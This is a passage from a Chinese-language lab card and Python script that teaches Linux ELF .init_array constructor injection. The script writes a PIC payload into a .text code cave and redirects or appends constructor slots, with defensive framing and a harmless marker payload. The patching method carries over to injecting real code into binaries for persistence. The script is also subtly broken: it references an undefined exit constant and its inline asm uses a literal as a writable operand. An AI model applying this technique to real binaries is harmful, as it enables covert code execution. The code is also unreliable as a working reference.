# Linux .init_array 构造器注入与 ELF 修补（R-C2X-264）
语言/运行时：Python 3.11+（pyelftools 0.29+；调用 gcc 11+、binutils 2.34+ 编译自备 C 源码） ｜ 平台与架构：Linux x86_64 隔离虚拟机（ELF64） ｜ 依赖与版本：gcc 11+、binutils 2.34+（`objcopy`、`ld`、`readelf`）、Python 3.11、pyelftools 0.29+ ｜ 前提与权限：普通用户；仅修补自备 `ctor.c` 生成的 `<VICTIM_ELF>`，不改系统或第三方程序；操作前先备份到 `<ELF_BACKUP>` ｜ 动作：变体 A 编译自备 `ctor.c` 观察 `__attribute__((constructor))` 在 `main` 前输出与 `DT_INIT_ARRAY` 顺序 → 变体 B `cp` 备份、pyelftools 读取 `.init_array` 节偏移/大小与 `DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ`、编译自备 PIC 载荷 `payload.o` 经 `objcopy`/`ld` 生成无外部重定位的代码字节、写入 `.text` 代码洞并按 `<ENTRY_OFFSET>` 定位、替换或追加 `.init_array` 槽位并必要时扩展 `DT_INIT_ARRAYSZ` 与节大小、`readelf -S -d` 校验节区与动态标签一致、`chmod +x` 运行观察输出，收尾用 `<ELF_BACKUP>` 还原 ｜ 占位符：`<VICTIM_ELF>`、`<PAYLOAD_SOURCE>`、`<ELF_BACKUP>`、`<ENTRY_OFFSET>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-264 的完整单文件教学实现 `elf_ctor_lab.py`（UTF-8 无 BOM），面向防守方与学习者，在 Linux x86_64 隔离虚拟机内说明 ELF 构造器数组 `.init_array` 如何被调用、自备二进制如何被静态修补以及修补后会留下哪些可观测痕迹。脚本内嵌三段自写 C/链接脚本模板：变体 A 用 `__attribute__((constructor(100/200)))` 生成 `<VICTIM_ELF>`，运行后按优先级在 `main` 之前输出固定标记；变体 B 先用 pyelftools 读取 `.init_array` 节与 `DT_INIT_ARRAY`（25）/`DT_INIT_ARRAYSZ`（27），再把自备 PIC 载荷 `payload.o` 经 `objcopy -O binary -j .labpayload` 与 `ld -shared -nostdlib` 校验后放入 `.text` 内预留的 4096 字节全零代码洞，最后以**链接期虚拟地址（VMA）**替换 `.init_array` 槽位或追加槽位并同步扩展 `DT_INIT_ARRAYSZ` 与 `.init_array` `sh_size`，用 `readelf -S -d` 交叉校验后 `chmod +x` 运行。

载荷只通过 Linux x86_64 `write(1, ...)` 系统调用向标准输出打印一行固定标记，不使用外部符号、不联网、不写 persistence、不读取凭据、不含真实恶意代码；`<PAYLOAD_SOURCE>` 允许换用读者自写的同约束 PIC C 源码，脚本在编译后强制检查 `readelf -r` 中 `.labpayload` 无外部重定位，否则拒绝修补。所有路径、标记与示例值均为隔离靶场占位或虚构值，不含真实域名、公网 IP、密钥、令牌或第三方二进制。只修补由本脚本或读者自备 `ctor.c` 生成的二进制，不修改系统程序、包管理器文件或第三方软件，操作前以 `<ELF_BACKUP>` 备份，收尾按备份还原并核对 SHA-256。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../项目文档/写作规范.md)。机制与观测依据库内 [ELF 代码节与 .init_array](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/代码节.md)、[ELF 动态链接相关节](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/动态链接相关节.md)、[Linux 持久化全景检测映射](../../../检测响应/持久化与启动链/Linux持久化全景/检测映射.md) 与 [Linux 进程注入与内存执行检测映射](../../../Linux/Linux与内核攻防/Linux进程注入与内存执行/检测映射.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **构造器执行链与顺序**。动态链接器完成重定位后按 `DT_INIT`（12）与 `DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 调用初始化函数；`DT_INIT_ARRAY` 指向 8 字节指针数组，`DT_INIT_ARRAYSZ` 是**字节数**，故条目数为 `DT_INIT_ARRAYSZ / 8`。GCC 把 `__attribute__((constructor(priority)))` 放入 `.init_array.<priority>`，链接器按优先级**升序**合并进 `.init_array`（小优先级先运行），同优先级按链接顺序。依赖库的构造器在被依赖对象初始化完成后、可执行文件 `main` 之前执行；库内 [代码节.md](../../../二进制/可执行文件/CTF-Wiki/ELF/结构/代码节.md) 第 5–27 行记载了依赖递归顺序与 `.init/.init_array` 在 `main` 前执行的语义。
2. **槽位值是链接期 VMA，不是文件偏移**。glibc `ld.so` 对 ET_EXEC 取 `l_addr = 0`，对 PIE/ET_DYN 在运行时把加载基址 `l_addr` 加到 `DT_INIT_ARRAY` 与每个槽位值上。因此无论 `-no-pie` 还是 `-pie`，写入 `.init_array` 的都是**链接期虚拟地址**（`cave_sh_addr + <ENTRY_OFFSET> + payload_ctor_offset`），不能写文件偏移，也不能自行再叠加运行时基址；否则 PIE 下必然跳错地址或 SIGSEGV。这正是清单「载荷重定位未处理（PIE 偏移）」的核对点。
3. **`.init_array` 与 `DT_INIT_ARRAYSZ` 的一致性不变量**。基线中 `.init_array` 的 `sh_addr` 应等于 `DT_INIT_ARRAY`、`sh_size` 应等于 `DT_INIT_ARRAYSZ`，且为 8 的倍数。追加槽位时本卡向 `.init_array` 之后紧邻的预留节 `.lab_initslots`（由内嵌 `lab_layout.ld` 以 `INSERT AFTER .init_array` 放置，8 个槽初始化为 `lab_noop` 合法函数指针）写入载荷 VMA，并同时把 `DT_INIT_ARRAYSZ` 与 `.init_array` `sh_size` 各加 8、把 `.lab_initslots` 的 `sh_addr`/`sh_offset` 各加 8 且 `sh_size` 减 8。这样 `readelf -S -d` 看到的节区与动态标签仍完全一致、无节区重叠，且 `PT_LOAD` 的 `p_filesz`/`p_memsz` 无需改动。若 `DT_INIT_ARRAYSZ` 与实际不符，loader 会忽略多余槽位或越界读取；若 `.lab_initslots` 不存在或不足 8 字节，则报「无空闲槽或剩余空间不足」并拒绝修补。
4. **代码洞与段权限**。内嵌 `ctor.c` 用 `__attribute__((section(".text"), used)) const unsigned char lab_cave[4096] = {0};` 在可执行 `.text` 节内预留 4096 字节全零区，确保代码洞可定位、可写盘、位于 `PF_X` 的 `PT_LOAD` 内，不依赖不同 gcc 版本偶然出现的对齐空隙。`<ENTRY_OFFSET>` 限定在 `[0, 4096 - len(payload.bin)]` 内；`find_cave` 同时校验目标节 `SHF_EXECINSTR` 与所属 `PT_LOAD` 的 `PF_X`，避免把载荷写进不可执行段导致运行期 SIGSEGV。载荷函数在 `.labpayload` 节内与字符串常量相邻，RIP 相对引用在节内闭合，故 `objcopy -O binary -j .labpayload` 得到的字节整体搬移后无需额外重定位。
5. **RELRO 的真实边界**。全 RELRO（`-Wl,-z,relro,-z,now`）会把 `.init_array` 所在页纳入 `PT_GNU_RELRO`，`ld.so` 在重定位后 `mprotect` 为只读。它**不阻止磁盘静态修补**，但会阻止构造器在运行期改写 `.init_array` 槽位；若扩展后的数组跨出 `PT_GNU_RELRO` 覆盖页，也可能出现保护边界错配。本卡基线用 `-Wl,-z,norelro` 编译以保留运行期可写性，同时在预检中显式报告 `PT_GNU_RELRO` 覆盖 `.init_array` 的风险，作为清单「RELRO 使 `.init_array` 只读」失败分支的判读依据。
6. **备份、原子写与还原**。修补前 `shutil.copy2` 把 `<VICTIM_ELF>` 复制到 `<ELF_BACKUP>` 并记录 SHA-256；修补先写同目录临时文件再 `os.replace` 原子替换，保留原文件权限位；`--restore` 从 `<ELF_BACKUP>` 还原并逐字节核对 SHA-256。补丁失败只影响自备靶场二进制，不触碰系统目录；`--selftest` 只检查工具版本、配置与只读 ELF 结构，不写任何文件。

## 配置、占位符与日志

占位符按 D02 第 2 节四层注入（命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏）。`<CONFIG_FILE>`、`<LOG_LEVEL>` 为 D02 固定占位符；`<VICTIM_ELF>`、`<PAYLOAD_SOURCE>`、`<ELF_BACKUP>`、`<ENTRY_OFFSET>` 为 R-C2X-264 清单行指定的本卡占位符（按 D02 命名规则映射为小写 JSON 字段与 `CSKF_*` 环境变量，登记 D02 第 2 节/D18 术语表由维护者同步，本卡不改公共文件）：

| 占位符 | 来源 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | D02 固定 | path，默认 `./cskf.json`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；UTF-8 无 BOM、顶层对象、≤1 MiB |
| `<LOG_LEVEL>` | D02 固定 | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | JSON Lines 日志过滤级别 |
| `<VICTIM_ELF>` | 清单行 | path，默认 `./lab/victim`；仅自备 `ctor.c` 生成的二进制 | `victim_elf` | `CSKF_VICTIM_ELF` | `CSKF_VICTIM_ELF_DEFAULT` | `--victim-elf` | 变体 A 输出与变体 B 修补目标 |
| `<PAYLOAD_SOURCE>` | 清单行 | path，默认空串（使用内嵌自写 `payload.c`）；自备 PIC C 源码 | `payload_source` | `CSKF_PAYLOAD_SOURCE` | `CSKF_PAYLOAD_SOURCE_DEFAULT` | `--payload-source` | 编译 `payload.o` 的源，须导出 `lab_payload_ctor` 且无外部重定位 |
| `<ELF_BACKUP>` | 清单行 | path，默认 `./lab/victim.bak`；修补前备份，收尾还原 | `elf_backup` | `CSKF_ELF_BACKUP` | `CSKF_ELF_BACKUP_DEFAULT` | `--elf-backup` | 修补前 `cp` 目标与 `--restore` 还原源 |
| `<ENTRY_OFFSET>` | 清单行 | uint32，默认 `0`；字节偏移，须落在 `.text` 代码洞可用范围内 | `entry_offset` | `CSKF_ENTRY_OFFSET` | `CSKF_ENTRY_OFFSET_DEFAULT` | `--entry-offset` | 载荷字节在代码洞内的起始偏移 |

脚本动作参数（命令行专有）：`build-a`（变体 A 生成并运行基线）、`patch`（变体 B 修补并运行；`--mode replace|append`，默认 `replace`；`--pie` 以 PIE 布局重建基线）、`verify`（`readelf -S -d` 与结构一致性校验）、`restore`（用 `<ELF_BACKUP>` 还原）、`selftest`（只读工具/配置/结构预检）。合并顺序：命令行 > `CSKF_*` > JSON > 编译期默认宏；显式 `--config` 不存在或不可读退出 1（`E_ARG` / `E_PERM`）；JSON 语法错误、BOM、非 UTF-8、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；字段类型不符、必填项非法、依赖缺失或 ELF 结构不一致退出 3（`E_VERIFY`）；`<ENTRY_OFFSET>` 越界退出 1（`E_ARG`），路径写权限被拒退出 4（`E_PERM`）。

隔离靶场 `cskf.json` 示例（只含本卡字段，合法 JSON 无注释）：

```json
{
  "log_level": "INFO",
  "victim_elf": "./lab/victim",
  "payload_source": "",
  "elf_backup": "./lab/victim.bak",
  "entry_offset": 0
}
```
条件：仅在隔离靶场临时目录使用；`payload_source` 留空表示使用脚本内嵌自写载荷；不含真实地址、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件不产生目标侧改动；`config.loaded` 只记合并后的日志级别与动作名，不打印配置原文、载荷字节或绝对路径。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `elfctor`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.loaded`、`tool.checked`、`variant_a.built`、`ctor.order.ok`、`elf.inspected`、`backup.written`、`payload.built`、`cave.found`、`elf.patched`、`readelf.verified`、`patched.exec.ok`、`branch.checked`、`restored`、`fatal`。

一条虚构的成功流程日志示例（时间戳与摘要前 8 位为示意，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"elfctor","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO action=patch"}
{"ts":"2026-12-23T08:00:00.240Z","level":"INFO","component":"elfctor","event":"elf.inspected","session_id":"","task_id":"","rc":0,"msg":"init_array consistent: slots=3 pie=0 relro=0"}
{"ts":"2026-12-23T08:00:00.355Z","level":"INFO","component":"elfctor","event":"elf.patched","session_id":"","task_id":"","rc":0,"msg":"append mode: payload vma written, DT_INIT_ARRAYSZ extended by 8","bytes":8}
{"ts":"2026-12-23T08:00:00.410Z","level":"INFO","component":"elfctor","event":"patched.exec.ok","session_id":"","task_id":"","rc":0,"msg":"payload marker observed before main marker"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本脚本自产记录，不是系统遥测；`msg` 只含阶段、槽位数、字节数与结果，不含载荷内容、完整哈希或本机绝对路径；运行修补后二进制产生的 stdout 标记属于靶场自产输出。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`selftest` 只读预检通过；`build-a` 构造器顺序断言通过；`patch`/`verify` 结构一致；`patched.exec.ok`；`restore` 后 SHA-256 一致 |
| 1 | `E_ARG` | 未知动作或参数、缺值；`<ENTRY_OFFSET>` 非整数或越界；`--mode` 非 `replace`/`append`；`<LOG_LEVEL>` 非枚举；显式 `--config` 不存在或不可读；`<ELF_BACKUP>` 已存在且未允许覆盖 |
| 2 | `E_INTERNAL` | `gcc`/`ld`/`objcopy`/`readelf` 执行中途异常、被修补二进制运行返回非 0 或崩溃、未预期 Python 异常（仅记类型名） |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB（`E_JSON`）；字段类型不符、`pyelftools`/binutils 版本或工具缺失、`.init_array`/`DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 不一致、无空闲槽、代码洞空间不足、段不可执行、RELRO 冲突、载荷 `.labpayload` 含外部重定位、PIE VMA 越段、构造器顺序断言失败（`E_VERIFY`） |
| 4 | `E_PERM` | 读取配置、写 `<VICTIM_ELF>`/`<ELF_BACKUP>`、`chmod +x` 或创建临时文件被拒 |

构建：`python3 -m py_compile elf_ctor_lab.py`（Python 3.11+、pyelftools 0.29+；运行环境另需 gcc 11+ 与 binutils 2.34+ 的 `gcc`/`ld`/`objcopy`/`readelf`；编译产物 `__pycache__` 与靶场二进制不提交）。

校验：`python3 elf_ctor_lab.py selftest`（只读检查工具版本、配置四层合并与现有 `<VICTIM_ELF>` 的 `.init_array`/`DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 一致性，不写文件；退出 0 表示预检通过）。

## 代码单元

源码按职责分为 9 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `elf_ctor_lab.py`。

### 1. 文件头、常量、错误类型与 D02 日志基础

本段给出 `elf_ctor_lab.py` 的运行前提、标准库与 pyelftools 导入、ELF64 标签/标志常量、`CardError` 受控异常以及 D02 JSON Lines 日志、子进程执行与 SHA-256 基础函数。`pyelftools` 缺失不在导入期直接退出，改为由后续依赖检查以 `E_VERIFY`（3）报告，使 `--help` 在无依赖环境仍可查看用法。

```python
# elf_ctor_lab.py 第 1/9 段：文件头、常量、错误类型与 D02 日志基础
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""elf_ctor_lab.py —— R-C2X-264 Linux .init_array 构造器注入与 ELF 修补教学脚本。
用途：在隔离靶场生成自备 ctor.c 基线（变体 A），并把自备 PIC 载荷修补进
      .text 代码洞与 .init_array 槽位（变体 B），输出可迁移的结构与运行观测。
输入：build-a|patch|verify|restore|selftest 动作与 D02 四层配置合并结果。
依赖：Python 3.11+、pyelftools 0.29+、gcc 11+、binutils 2.34+（仅 Linux x86_64）。
输出：stderr 上 D02 JSON Lines 日志；stdout 上动作摘要；退出码 0–4。
边界：只操作自备二进制，不联网、不读凭据、不改系统或第三方程序。
"""
from __future__ import annotations

import argparse
import dataclasses
import datetime
import hashlib
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Any

# pyelftools 采用延迟校验：缺失时置 None，由 require_deps 以 E_VERIFY 退出，保证 --help 可用。
try:
    from elftools.elf.elffile import ELFFile
except ImportError:  # pragma: no cover - 依赖缺失由运行期检查报告
    ELFFile = None  # type: ignore[assignment,misc]

# D02 第 5.1 节进程退出码与第 4 节日志级别顺序；组件名全卡固定为 elfctor。
EXIT_OK, EXIT_ARG, EXIT_NET, EXIT_VERIFY, EXIT_PERM = 0, 1, 2, 3, 4
COMPONENT = "elfctor"
LOG_LEVEL = "INFO"
LEVEL_ORDER = {"DEBUG": 10, "INFO": 20, "WARN": 30, "ERROR": 40}

# ELF64 常量：动态标签、程序头类型/标志、节头标志；槽位按 x86_64 8 字节计。
DT_INIT = 12
DT_INIT_ARRAY = 25
DT_INIT_ARRAYSZ = 27
DT_TAG_NAMES = {"DT_INIT": DT_INIT, "DT_INIT_ARRAY": DT_INIT_ARRAY,
                "DT_INIT_ARRAYSZ": DT_INIT_ARRAYSZ}
PT_LOAD = 1
PT_GNU_RELRO = 0x6474E552
PF_X, PF_W = 0x1, 0x2
SHF_WRITE, SHF_ALLOC, SHF_EXECINSTR = 0x1, 0x2, 0x4
SLOT_SIZE = 8
CAVE_SIZE = 4096
# ELF64 节头字段偏移：sh_addr(16)、sh_offset(24)、sh_size(32)，供追加时同步节大小。
SHDR_ADDR_OFF, SHDR_OFFSET_OFF, SHDR_SIZE_OFF = 0x10, 0x18, 0x20


class CardError(Exception):
    """受控错误：携带 D02 退出码、短码与不含敏感信息的简短原因。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(detail)
        self.code = code
        self.short = short
        self.detail = detail


def utc_ms() -> str:
    """返回 RFC 3339 UTC 毫秒时间戳（带 Z），用于 D02 日志 ts 字段。"""
    now = datetime.datetime.now(datetime.timezone.utc)
    return now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"


def emit_log(level: str, event: str, rc: int, msg: str, **extra: Any) -> None:
    """按 D02 第 4 节写单行 JSON Lines 到 stderr；低于 LOG_LEVEL 的行不写。"""
    if LEVEL_ORDER.get(level, 0) < LEVEL_ORDER.get(LOG_LEVEL, 20):
        return
    rec: dict[str, Any] = {
        "ts": utc_ms(), "level": level, "component": COMPONENT,
        "event": event, "session_id": "", "task_id": "",
        "rc": rc, "msg": msg[:256],
    }
    rec.update(extra)
    print(json.dumps(rec, ensure_ascii=False, separators=(",", ":")), file=sys.stderr)


def run_cmd(argv: list[str]) -> subprocess.CompletedProcess[str]:
    """执行外部工具并收集输出；工具缺失归 E_VERIFY(3)，非零退出归 E_INTERNAL(2)。"""
    try:
        return subprocess.run(argv, check=False, capture_output=True, text=True,
                              errors="replace")
    except OSError as exc:
        raise CardError(EXIT_VERIFY, "E_VERIFY",
                        f"tool unavailable: {Path(argv[0]).name} ({type(exc).__name__})") from exc


def require_cmd_ok(argv: list[str], purpose: str) -> subprocess.CompletedProcess[str]:
    """运行必须成功的命令；失败时只回传退出码与工具名，不回传本机路径。"""
    proc = run_cmd(argv)
    if proc.returncode != 0:
        raise CardError(EXIT_INTERNAL, "E_INTERNAL",
                        f"{purpose} failed: {Path(argv[0]).name} rc={proc.returncode}")
    return proc


def sha256_file(path: str | Path) -> str:
    """计算文件 SHA-256；用于备份/还原核对与前后差异统计，不输出载荷原文。"""
    digest = hashlib.sha256()
    with open(path, "rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            digest.update(chunk)
    return digest.hexdigest()
```
条件：见卡头前提；仅依赖 Python 3.11+ 标准库与 pyelftools 0.29+，工具缺失或版本不符在后续检查中按 E_VERIFY 退出，不在导入期终止 `--help`。
检测/噪声：本段纯内存初始化，不创建文件、不写注册表或系统状态；无独立可观测行为，随主流程触发。

### 2. 配置四层合并与命令行参数校验

本段实现 D02 第 3 节合并顺序（命令行 > `CSKF_*` > JSON > 编译期默认宏）与参数校验。`Config` 集中保存动作、路径、偏移与模式；`parse_args` 用 `None` 区分「未传」与「显式传空」，保证环境变量与 JSON 层不被默认值意外覆盖；`resolve_config` 对 JSON 语法、字段类型、`<LOG_LEVEL>` 枚举与 `<ENTRY_OFFSET>` 范围逐项校验并按 `<LOG_LEVEL>` 设置全局日志门槛。

```python
# elf_ctor_lab.py 第 2/9 段：配置四层合并与命令行参数校验
@dataclasses.dataclass
class Config:
    """合并后的运行配置；所有路径按当前工作目录解析，不含真实主机信息。"""
    action: str = "selftest"
    log_level: str = "INFO"
    victim_elf: str = "./lab/victim"
    payload_source: str = ""
    elf_backup: str = "./lab/victim.bak"
    entry_offset: int = 0
    mode: str = "replace"
    pie: bool = False


CONFIG_KEYS = ("log_level", "victim_elf", "payload_source", "elf_backup", "entry_offset")
INT_KEYS = {"entry_offset"}
PATH_KEYS = {"victim_elf", "payload_source", "elf_backup"}
VALID_ACTIONS = ("build-a", "patch", "verify", "restore", "selftest")


class CardArgumentParser(argparse.ArgumentParser):
    """把 argparse 参数错误映射为 D02 退出码 1（E_ARG），--help 仍退出 0。"""

    def error(self, message: str) -> None:
        raise CardError(EXIT_ARG, "E_ARG", "invalid arguments or missing value")


def parse_args(argv: list[str]) -> argparse.Namespace:
    """解析动作与覆盖项；未知参数或缺值抛 E_ARG(1)，--help 退出 0。"""
    parser = CardArgumentParser(
        prog="elf_ctor_lab.py",
        description="Linux .init_array constructor injection & ELF patching lab (self-built ELF only)")
    parser.add_argument("action", nargs="?", choices=VALID_ACTIONS, default=None,
                        help="build-a | patch | verify | restore | selftest")
    parser.add_argument("--config", default=None, help="config file path (D02 <CONFIG_FILE>)")
    parser.add_argument("--log-level", default=None, choices=list(LEVEL_ORDER),
                        help="DEBUG | INFO | WARN | ERROR")
    parser.add_argument("--victim-elf", default=None, help="self-built target ELF path")
    parser.add_argument("--payload-source", default=None, help="optional self-written PIC C source")
    parser.add_argument("--elf-backup", default=None, help="backup path before patching")
    parser.add_argument("--entry-offset", default=None, help="byte offset inside .text cave")
    parser.add_argument("--mode", choices=("replace", "append"), default=None,
                        help="patch mode: replace first slot or append one slot")
    parser.add_argument("--pie", action="store_true", default=None,
                        help="rebuild baseline as PIE (ET_DYN) before patch")
    return parser.parse_args(argv)


def load_json_layer(path: str, explicit: bool) -> dict[str, Any]:
    """读取可选 JSON 配置层；显式指定但不存在报 E_ARG，语法/编码错误报 E_JSON。"""
    cfg_path = Path(path)
    if not cfg_path.exists():
        if explicit:
            raise CardError(EXIT_ARG, "E_ARG", "explicit config file not found")
        return {}
    raw = cfg_path.read_bytes()
    if len(raw) > 1048576:
        raise CardError(EXIT_VERIFY, "E_JSON", "config exceeds 1 MiB")
    if raw.startswith(b"\xef\xbb\xbf") or b"\x00" in raw:
        raise CardError(EXIT_VERIFY, "E_JSON", "config has BOM or NUL byte")
    try:
        obj = json.loads(raw.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError) as exc:
        raise CardError(EXIT_VERIFY, "E_JSON", f"invalid JSON config: {type(exc).__name__}") from exc
    if not isinstance(obj, dict):
        raise CardError(EXIT_VERIFY, "E_JSON", "config top level must be object")
    return obj


def resolve_config(args: argparse.Namespace) -> Config:
    """按命令行 > 环境变量 > JSON > 编译默认合并并校验；返回最终 Config。"""
    cfg = Config()
    cfg_path = args.config or os.environ.get("CSKF_CONFIG") or "./cskf.json"
    explicit = bool(args.config or os.environ.get("CSKF_CONFIG"))
    json_layer = load_json_layer(cfg_path, explicit)
    for key in CONFIG_KEYS:
        cli_val = getattr(args, key, None)
        env_val = os.environ.get("CSKF_" + key.upper())
        if cli_val is not None:
            value: Any = cli_val
        elif env_val is not None and env_val != "":
            value = env_val
        elif key in json_layer:
            value = json_layer[key]
        else:
            continue
        if key in INT_KEYS:
            try:
                parsed_int = int(value) if not isinstance(value, bool) else -1
            except (TypeError, ValueError) as exc:
                raise CardError(EXIT_VERIFY, "E_VERIFY", f"{key} must be integer") from exc
            setattr(cfg, key, parsed_int)
        elif isinstance(value, str):
            if key in PATH_KEYS and len(value) > 260:
                raise CardError(EXIT_ARG, "E_ARG", f"{key} path too long")
            setattr(cfg, key, value)
        else:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"{key} has wrong JSON type")
    cfg.action = args.action or "selftest"
    cfg.mode = args.mode or cfg.mode
    if args.pie:
        cfg.pie = True
    if cfg.log_level not in LEVEL_ORDER:
        raise CardError(EXIT_ARG, "E_ARG", "log_level not in enum")
    if cfg.entry_offset < 0 or cfg.entry_offset > CAVE_SIZE:
        raise CardError(EXIT_ARG, "E_ARG", "entry_offset out of cave range")
    if cfg.mode not in ("replace", "append"):
        raise CardError(EXIT_ARG, "E_ARG", "mode not in replace/append")
    global LOG_LEVEL
    LOG_LEVEL = cfg.log_level
    return cfg
```
条件：见卡头前提；`<ENTRY_OFFSET>` 上限暂按内嵌基线 4096 字节代码洞检查，后续 `find_cave` 再按实际载荷长度精确核对；显式 `--config` 不存在退出 1，JSON 非法退出 3。
检测/噪声：无独立可观测行为，随主流程触发；`config.loaded` 不打印 JSON 内容、路径原文或环境变量值。

### 3. 自写 C 模板与变体 A 基线构建

本段内嵌三份自写模板：`ctor.c` 生成含两级优先级构造器、4096 字节 `.text` 全零代码洞与 `.lab_initslots` 预留槽的基线；`payload.c` 生成仅用 `write(1, ...)` 系统调用的 PIC 载荷（函数与字符串同处 `.labpayload` 节，节内 RIP 相对引用闭合）；`lab_layout.ld` 用 `INSERT AFTER .init_array` 保证预留槽紧随构造器数组。`build_variant_a` 调用 gcc 生成 `<VICTIM_ELF>`，`run_variant_a` 运行并断言 `prio=100 → prio=200 → main` 顺序。

```python
# elf_ctor_lab.py 第 3/9 段：自写 C 模板与变体 A 基线构建
CTOR_C = r"""/* ctor.c —— R-C2X-264 自备基线程序（仅隔离靶场，无网络与外部依赖） */
#include <stdio.h>
/* 在 .text（RX PT_LOAD）内预留 4096 字节全零代码洞，供变体 B 放置 PIC 载荷。 */
__attribute__((section(".text"), used))
const unsigned char lab_cave[4096] = {0};
/* 空构造器：为 .lab_initslots 的预留槽提供合法函数指针，避免 loader 调用空指针。 */
static void lab_noop(void) {}
/* 追加模式预留的 8 个合法槽；基线阶段 DT_INIT_ARRAYSZ 不覆盖此节。 */
__attribute__((section(".lab_initslots"), used))
void *lab_reserved_slots[8] = { lab_noop, lab_noop, lab_noop, lab_noop,
                                lab_noop, lab_noop, lab_noop, lab_noop };
/* 优先级 200 的构造器：在 main 前、prio=100 之后输出标记。 */
__attribute__((constructor(200), used))
static void lab_ctor_200(void) { fputs("[LAB] ctor prio=200 before main\n", stdout); }
/* 优先级 100 的构造器：验证 GCC 按优先级升序合并进 .init_array。 */
__attribute__((constructor(100), used))
static void lab_ctor_100(void) { fputs("[LAB] ctor prio=100 before main\n", stdout); }
/* 程序入口：构造器数组执行完毕后才进入 main。 */
int main(int argc, char **argv) {
    (void)argc; (void)argv;
    fputs("[LAB] main entered\n", stdout);
    return 0;
}
"""

PAYLOAD_C = r"""/* payload.c —— 自备 PIC 载荷：仅写 fd 1 一条固定标记，不调用外部函数 */
/* 字符串与函数同处 .labpayload 节，RIP 相对引用在节内闭合，搬移后无需重定位。 */
__attribute__((section(".labpayload"), used))
static const char lab_msg[] =
    "[LAB] .init_array payload constructor ran before main\n";
/* 构造器语义函数：以 write(1, lab_msg, sizeof-1) 系统调用输出标记（x86_64 Linux）。 */
__attribute__((section(".labpayload"), used, visibility("hidden")))
void lab_payload_ctor(void) {
    unsigned long len = sizeof(lab_msg) - 1;
    /* rax=1(SYS_write), rdi=1(stdout), rsi=lab_msg, rdx=len；rcx/r11 由 syscall 破坏。 */
    __asm__ volatile("syscall"
        : "+a"(1UL), "+D"(1UL), "+S"(lab_msg), "+d"(len)
        : : "rcx", "r11", "memory");
}
"""

LAYOUT_LD = r"""/* lab_layout.ld —— 将 .lab_initslots 紧接 .init_array 之后，便于追加槽位 */
SECTIONS {
  .lab_initslots : ALIGN(8) { KEEP(*(.lab_initslots)) }
} INSERT AFTER .init_array;
"""


def build_variant_a(cfg: Config, work: Path) -> None:
    """生成自检用 ctor.c 与链接脚本，编译自备基线到 <VICTIM_ELF>；失败按退出码抛出。"""
    ctor_src = work / "ctor.c"
    ld_script = work / "lab_layout.ld"
    ctor_src.write_text(CTOR_C, encoding="utf-8")
    ld_script.write_text(LAYOUT_LD, encoding="utf-8")
    out = Path(cfg.victim_elf)
    out.parent.mkdir(parents=True, exist_ok=True)
    # -Wl,-z,norelro 保持 .init_array 运行期可写；-T 使用 INSERT 脚本不替换默认布局。
    flags = ["-Wl,-T," + str(ld_script), "-Wl,-z,norelro"]
    flags += (["-fPIE", "-pie"] if cfg.pie else ["-fno-pie", "-no-pie"])
    cmd = ["gcc", "-O0", "-fno-stack-protector", *flags, str(ctor_src), "-o", str(out)]
    require_cmd_ok(cmd, "build variant A baseline")
    os.chmod(out, 0o755)
    emit_log("INFO", "variant_a.built", EXIT_OK,
             f"self-built baseline created: pie={int(cfg.pie)}")


def run_variant_a(cfg: Config) -> list[str]:
    """运行自备基线并按行断言构造器优先级顺序先于 main；失败以 E_VERIFY(3) 抛出。"""
    proc = require_cmd_ok([cfg.victim_elf], "run variant A baseline")
    lines = [ln for ln in proc.stdout.splitlines() if ln.startswith("[LAB] ")]
    expected = ["[LAB] ctor prio=100 before main",
